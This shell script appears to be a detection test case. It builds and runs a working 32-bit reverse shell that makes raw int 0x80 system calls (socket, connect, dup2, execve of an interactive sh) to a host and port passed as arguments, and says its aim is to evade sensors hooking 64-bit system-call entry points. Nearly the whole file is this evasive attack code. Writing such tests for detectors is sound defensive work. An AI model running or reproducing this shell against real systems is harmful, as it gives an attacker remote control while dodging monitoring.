#!/bin/sh
# @file c-int80.sh
# @brief A 32-bit program with no C library makes every system call through the old int 0x80 gate: socket, connect, dup2 and execve of sh.
# @author Santiago Caicedo
#
# source: a way around sensors that hook the 64-bit system call entry points
# mode: reverse-tcp
# needs: cc
# expect: alert
# rule: R1
# severity: critical

# The gate is one of x86: there is nothing like it to go around on another architecture.
[ "$(uname -m)" = x86_64 ] || exit 77
dir=$(mktemp -d) || exit 1
IFS=. read -r a b c d <<ADDR
$1
ADDR
cat > "$dir/shell.c" <<'SRC'
/* System call numbers of the 32-bit interface. */
#define SYS_EXIT 1
#define SYS_EXECVE 11
#define SYS_DUP2 63
#define SYS_SOCKET 359
#define SYS_CONNECT 362

static long call(long n, long a, long b, long c)
{
	long ret;

	__asm__ volatile("int $0x80" : "=a"(ret) : "a"(n), "b"(a), "c"(b), "d"(c) : "memory");
	return ret;
}

struct address {
	unsigned short family;
	unsigned short port;
	unsigned int addr;
	char zero[8];
};

static char *args[] = { "sh", "-i", 0 };

void _start(void)
{
	struct address to = { 2, (unsigned short)((PORT & 0xff) << 8 | PORT >> 8), ADDR, { 0 } };
	long fd = call(SYS_SOCKET, 2, 1, 0);

	if (fd < 0 || call(SYS_CONNECT, fd, (long)&to, sizeof(to)) < 0)
		call(SYS_EXIT, 1, 0, 0);
	call(SYS_DUP2, fd, 0, 0);
	call(SYS_DUP2, fd, 1, 0);
	call(SYS_DUP2, fd, 2, 0);
	call(SYS_EXECVE, (long)"/bin/sh", (long)args, 0);
	call(SYS_EXIT, 1, 0, 0);
}
SRC
# Neither a 32-bit toolchain nor a kernel that runs 32-bit programs is everywhere.
cc -m32 -O1 -static -nostdlib -ffreestanding -fno-pic -no-pie -fno-stack-protector \
	-DPORT="$2" -DADDR="$(( (d << 24) | (c << 16) | (b << 8) | a ))u" \
	-o "$dir/shell" "$dir/shell.c" 2>"$dir/errors" || exit 77
"$dir/shell"
status=$?
[ "$status" = 126 ] && exit 77
exit "$status"
